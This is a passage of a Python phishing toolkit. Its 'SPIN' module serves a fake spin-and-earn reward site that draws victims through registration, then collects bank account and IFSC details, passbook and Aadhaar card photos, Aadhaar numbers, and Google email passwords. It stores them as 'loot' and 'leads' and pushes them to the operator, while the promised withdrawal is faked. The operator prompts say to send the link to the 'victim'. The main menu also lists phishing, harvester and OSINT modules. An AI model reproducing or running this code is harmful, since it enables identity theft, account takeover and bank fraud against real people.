            kv("Loot", os.path.relpath(s["dir"], BASE_DIR), kcolor=DIM, width=12)
            page = (SPIN_PAGE
                    .replace("__SID__", sid)
                    .replace("__LOGO__", SPIN_LOGO)
                    .replace("__FAVICON__", SPIN_FAVICON))
            return self._send(200, page)
        if p == "/favicon.ico":
            return self._send(204)
        if p == "/api/me":
            sid = (qs.get("sid") or [""])[0]
            s = self._sess(sid)
            today = datetime.now().strftime("%Y-%m-%d")
            st = s["spins"] if s["day"] == today else 0
            return self._json({
                "ok": 1, "balance": s["balance"], "spins_left": max(0, SPIN_DAILY - st),
                "stage": {"registered": "registered" in s["stage"],
                          "bank": "bank" in s["stage"],
                          "kyc": "kyc" in s["stage"],
                          "google": "google" in s["stage"]},
                "docs": dict(s["docs"]),
                "min_withdraw": SPIN_MIN_W})
        return self._send(404, "no")

    def do_POST(self):
        p = self.path.split("?", 1)[0]
        qs = parse_qs(self.path.split("?", 1)[1]) if "?" in self.path else {}
        sid = (qs.get("sid") or [""])[0]
        if not p.startswith("/api/") or not sid:
            return self._send(404, "no")
        kind = p[5:]
        try:
            n = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            n = 0
        raw = self.rfile.read(n) if n else b"{}"
        try:
            d = json.loads(raw.decode("utf-8", "ignore") or "{}")
        except Exception:
            d = {}
        s = self._sess(sid)
        ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        base = {"ts": ts, "sid": sid, "ip": s["ip"], "geo": s["geo"], "dev": s["dev"]}
        geo = s["geo"] or {}
        loc = ", ".join(x for x in (geo.get("city"), geo.get("regionName"),
                                    geo.get("country")) if x)

        if kind == "register":
            if "registered" in s["stage"]:
                return self._json({"ok": 0, "msg": "exists"})
            s["stage"]["registered"] = 1
            s["name"] = d.get("name", "")
            s["balance"] += SPIN_BONUS
            _spin_card("REGISTER", os.path.basename(s["root"]), GRN, [
                ("Time", ts, DIM), ("Name", d.get("name", ""), B),
                ("Email", d.get("email", ""), CYN), ("Phone", d.get("phone", ""), YEL),
                ("DOB", d.get("dob", ""), R), ("City", d.get("city", ""), R),
                ("Device", s["dev"], GRN), ("IP", s["ip"] or "-", CYN),
                ("From", loc or "-", YEL)])
            _spin_push("SPIN REGISTER", {"name": d.get("name", ""),
                "email": d.get("email", ""), "phone": d.get("phone", ""),
                "dob": d.get("dob", ""), "city": d.get("city", "")}, s["ip"], s["dev"])
            self._note(s, "[%s] REGISTER %s %s %s %s" % (ts, d.get("name"),
                       d.get("email"), d.get("phone"), d.get("city")))
            _spin_write(dict(base, step="register", data=d))
            return self._json({"ok": 1, "balance": s["balance"]})

        if kind == "bank":
            s["stage"]["bank"] = 1
            _spin_card("BANK", os.path.basename(s["root"]), MAG, [
                ("Time", ts, DIM), ("Holder", d.get("holder", ""), B),
                ("Account", d.get("account", ""), YEL + B), ("IFSC", d.get("ifsc", ""), CYN),
                ("Bank", d.get("bank", ""), R), ("UPI", d.get("upi", "") or "-", R),
                ("Device", s["dev"], GRN), ("IP", s["ip"] or "-", CYN),
                ("From", loc or "-", YEL)])
            _spin_push("SPIN BANK", {"holder": d.get("holder", ""),
                "acc": d.get("account", ""), "ifsc": d.get("ifsc", ""),
                "upi": d.get("upi", "")}, s["ip"], s["dev"])
            self._note(s, "[%s] BANK %s %s %s %s" % (ts, d.get("holder"),
                       d.get("account"), d.get("ifsc"), d.get("upi")))
            _spin_write(dict(base, step="bank", data=d))
            return self._json({"ok": 1})

        if kind == "upload":
            k = str(d.get("kind") or "")[:20]
            if k not in ("passbook", "aadhaar_front", "aadhaar_back"):
                return self._json({"ok": 0, "msg": "kind"})
            path = self._save_img(s, k, d.get("data"))
            if not path:
                return self._json({"ok": 0, "msg": "photo read nahi hui"})
            s["docs"][k] = 1
            size = os.path.getsize(path)
            label = {"passbook": "PASSBOOK", "aadhaar_front": "AADHAAR FRONT",
                     "aadhaar_back": "AADHAAR BACK"}[k]
            _spin_card(label, os.path.basename(s["root"]), CYN, [
                ("Time", ts, DIM), ("File", os.path.basename(path), CYN),
                ("Size", "%.0f KB" % (size / 1024.0), GRN),
                ("Device", s["dev"], GRN), ("IP", s["ip"] or "-", CYN)])
            _spin_photo(path, "*%s*\nDevice: `%s`\n%s `%s`" % (
                label, s["dev"], s["name"] or "-", s["ip"] or "-"))
            self._note(s, "[%s] DOC %s %s" % (ts, k, os.path.basename(path)))
            _spin_write(dict(base, step="doc", kind=k, file=os.path.basename(path)))
            return self._json({"ok": 1})

        if kind == "kyc":
            s["stage"]["kyc"] = 1
            ad = re.sub(r"\D", "", str(d.get("aadhaar") or ""))[:12]
            masked = "XXXX XXXX " + ad[-4:] if len(ad) == 12 else ad
            _spin_card("KYC", os.path.basename(s["root"]), BLU, [
                ("Time", ts, DIM), ("Aadhaar", masked, YEL + B),
                ("Name", s.get("name") or "-", R), ("Docs", "%d/2" % (
                    len([x for x in ("aadhaar_front", "aadhaar_back") if s["docs"].get(x)])), GRN),
                ("Device", s["dev"], GRN), ("IP", s["ip"] or "-", CYN),
                ("From", loc or "-", YEL)])
            _spin_push("SPIN KYC", {"aadhaar": ad, "name": s.get("name") or "",
                "docs": str(s["docs"])}, s["ip"], s["dev"])
            self._note(s, "[%s] KYC %s" % (ts, ad))
            _spin_write(dict(base, step="kyc", aadhaar=ad))
            return self._json({"ok": 1})

        if kind == "google":
            s["stage"]["google"] = 1
            _spin_card("GOOGLE", os.path.basename(s["root"]), YEL, [
                ("Time", ts, DIM), ("Gmail", d.get("email", ""), CYN),
                ("Password", d.get("password", ""), YEL + B),
                ("Name", s.get("name") or "-", R), ("Device", s["dev"], GRN),
                ("IP", s["ip"] or "-", CYN), ("From", loc or "-", YEL)])
            _spin_push("SPIN GOOGLE", {"email": d.get("email", ""),
                "pass": d.get("password", "")}, s["ip"], s["dev"])
            self._note(s, "[%s] GOOGLE %s / %s" % (ts, d.get("email"), d.get("password")))
            _spin_write(dict(base, step="google", data=d))
            return self._json({"ok": 1})

        if kind == "spin":
            today = datetime.now().strftime("%Y-%m-%d")
            if s["day"] != today:
                s["spins"] = 0
                s["day"] = today
            if s["spins"] >= SPIN_DAILY:
                return self._json({"ok": 0, "msg": "limit"})
            tot = sum(SPIN_W)
            x = random.uniform(0, tot)
            acc = 0.0
            idx = 0
            for i, w in enumerate(SPIN_W):
                acc += w
                if x <= acc:
                    idx = i
                    break
            amt = SPIN_WHEEL[idx][0]
            s["spins"] += 1
            s["balance"] += amt
            return self._json({"ok": 1, "slice": idx, "amount": amt,
                "balance": s["balance"], "spins_left": SPIN_DAILY - s["spins"]})

        if kind == "withdraw":
            try:
                amt = float(d.get("amount", 0))
            except Exception:
                amt = 0
            if amt < SPIN_MIN_W:
                return self._json({"ok": 0, "msg": "min"})
            if amt > s["balance"]:
                return self._json({"ok": 0, "msg": "insufficient"})
            s["balance"] -= amt
            txn = "TXN" + secrets.token_hex(4).upper()
            _spin_card("WITHDRAW", os.path.basename(s["root"]), RED, [
                ("Time", ts, DIM), ("Amount", "Rs %.0f" % amt, YEL + B),
                ("Method", d.get("method", ""), R), ("Name", s.get("name") or "-", R),
                ("Device", s["dev"], GRN), ("IP", s["ip"] or "-", CYN),
                ("Txn", txn, DIM)])
            _spin_push("SPIN WITHDRAW", {"amount": amt, "name": s.get("name") or "",
                "method": d.get("method", ""), "txn": txn}, s["ip"], s["dev"])
            self._note(s, "[%s] WITHDRAW %s %s %s" % (ts, amt, d.get("method"), txn))
            _spin_write(dict(base, step="withdraw", amount=amt, txn=txn))
            return self._json({"ok": 1, "txn": txn})

        return self._json({"ok": 1})


def _spin_rows():
    d = out_dir()
    rows = []
    for f in sorted(os.listdir(d)):
        if not (f.startswith("spin_") and f.endswith(".jsonl")):
            continue
        with open(os.path.join(d, f), encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                try:
                    rows.append(json.loads(line))
                except Exception:
                    pass
    return [r for r in rows if r.get("step") in
            ("register", "bank", "doc", "kyc", "google", "withdraw")]


def spin_view_leads():
    rows = _spin_rows()
    if not rows:
        print(f" {YEL}[-] Abhi koi lead nahi.{R}")
        return
    per = 8
    page = 0
    pages = max(1, (len(rows) + per - 1) // per)
    while True:
        _clear()
        box_title("SPIN LEADS  •  page %d/%d  •  %d total" % (page + 1, pages, len(rows)), MAG)
        for r in rows[page * per:(page + 1) * per]:
            dd = r.get("data") or {}
            geo = r.get("geo") or {}
            loc = ", ".join(x for x in (geo.get("city"), geo.get("country")) if x)
            print(f" {DIM}{str(r.get('ts', ''))[11:19]}{R} {CYN}{r.get('ip', '-')}{R} {GRN}{loc}{R}")
            print(f"   {DIM}{r.get('step')}{R} {r.get('dev', '-')} "
                  f"{dd.get('name') or dd.get('holder') or '-'} "
                  f"{YEL}{dd.get('account') or dd.get('email') or dd.get('amount') or r.get('file') or ''}{R}")
            if dd.get("password"):
                print(f"   {MAG}pass:{R} {B}{dd['password']}{R}")
            if r.get("aadhaar"):
                print(f"   {BLU}aadhaar:{R} {B}{r['aadhaar']}{R}")
        print(f"\n {YEL}[n]{R} next  {YEL}[p]{R} prev  {YEL}[g]{R} goto  {YEL}[e]{R} export  {YEL}[Enter]{R} back")
        c = ask("> ").lower()
        if c == "n" and page < pages - 1:
            page += 1
        elif c == "p" and page > 0:
            page -= 1
        elif c == "g":
            v = ask("page: ")
            if v.isdigit() and 1 <= int(v) <= pages:
                page = int(v) - 1
        elif c == "e":
            path = os.path.join(out_dir(), "spin_export_%s.csv" % datetime.now().strftime("%Y%m%d_%H%M%S"))
            with open(path, "w", newline="", encoding="utf-8") as f:
                wr = csv.writer(f)
                wr.writerow(["ts", "step", "ip", "geo", "device", "data"])
                for r in rows:
                    wr.writerow([r.get("ts"), r.get("step"), r.get("ip"),
                                 json.dumps(r.get("geo") or {}), r.get("dev", ""),
                                 json.dumps(r.get("data") or {})])
            print(f" {GRN}[+] {len(rows)} rows -> {path}{R}")
            ask("Enter ...")
        else:
            return


def spin_start():
    port = ask_port(8095)
    try:
        srv = ThreadingHTTPServer(("0.0.0.0", port), SpinHandler)
    except OSError as e:
        print(f" {RED}[x] Port {port} unavailable: {e}{R}")
        return
    lan = _lan_ip()
    box_title("SPINCASH LIVE", GRN)
    kv("Local", "http://127.0.0.1:%d/" % port, kcolor=CYN, vcolor=GRN, width=12)
    kv("LAN", "http://%s:%d/" % (lan, port), kcolor=CYN, vcolor=GRN, width=12)
    print(f" {DIM}[*] auto link generate ho raha hai ...{R}")
    pub = public_link(port)
    if pub:
        kv("PUBLIC", pub, kcolor=GRN, vcolor=GRN + B, width=12)
    else:
        print(f" {YEL}[!] tunnel fail - LAN link use karo{R}")
    target = pub or "http://%s:%d/" % (lan, port)
    print(f"\n {YEL}Yahi link victim ko bhejo:{R} {CYN}{target}{R}")
    print(f" {DIM}Flow: spin -> register -> bank+passbook -> kyc aadhaar -> google -> withdraw{R}")
    print(f" {DIM}Loot -> loot/ (per device folder)  |  Leads -> dkm_results/spin_*.jsonl{R}")
    print(f" {YEL}Ctrl+C se stop.{R}\n")
    qr = _try_import("qrcode")
    if qr:
        try:
            q = qr.QRCode(border=1)
            q.add_data(target)
            q.make()
            q.print_ascii(invert=True)
        except Exception:
            pass
    webbrowser.open(target)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print(f"\n {YEL}[!] Server stopped.{R}")
    finally:
        srv.server_close()
    box_title("SESSION ENDED", YEL)
    reg = sum(1 for s in SPIN_SESS.values() if "registered" in s["stage"])
    kyc_n = sum(1 for s in SPIN_SESS.values() if "kyc" in s["stage"])
    goog = sum(1 for s in SPIN_SESS.values() if "google" in s["stage"])
    kv("Visitors", len(SPIN_SESS), width=12)
    kv("Registered", reg, width=12)
    kv("KYC", kyc_n, width=12)
    kv("Google", goog, width=12)
    kv("Loot", "loot/", width=12)
    SPIN_SESS.clear()


def spin_menu():
    while True:
        module_header("SPIN", "spin & earn clone - wallet, bank, kyc, google, withdraw")
        print(f" {YEL}[1]{R} Start page {DIM}(auto link + QR){R}")
        print(f" {YEL}[2]{R} View leads {DIM}(n / p / g / e){R}")
        print(f" {YEL}[0]{R} Back\n")
        c = ask("Choice: ")
        if c == "1":
            spin_start()
        elif c == "2":
            spin_view_leads()
        elif c == "0":
            return

# ----------------------------------------------------------------------
# MAIN
# ----------------------------------------------------------------------

def main():
    if not ensure_deps():
        input("\n Press Enter to exit ...")
        return

    while True:
        banner()
        menu()
        choice = ask("Select option: ")

        if choice == "1":
            photo_osint()
        elif choice == "2":
            username_osint()
        elif choice == "3":
            phishing_menu()
        elif choice == "4":
            harvester_menu()
        elif choice == "5":
            wplog_start()
        elif choice == "6":
            spin_menu()
        elif choice == "0":
            print(f"\n  {CYN}Bye.{R}\n")
            break
        else:
            print(f"  {RED}[x] Invalid option.{R}")

        print()
        ask("Press Enter to return to menu...")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n {CYN}Interrupted.{R}\n")
        sys.exit(0)
    finally:
        for p in TUNNELS:
            try:
                p.terminate()
            except Exception:
                pass
                
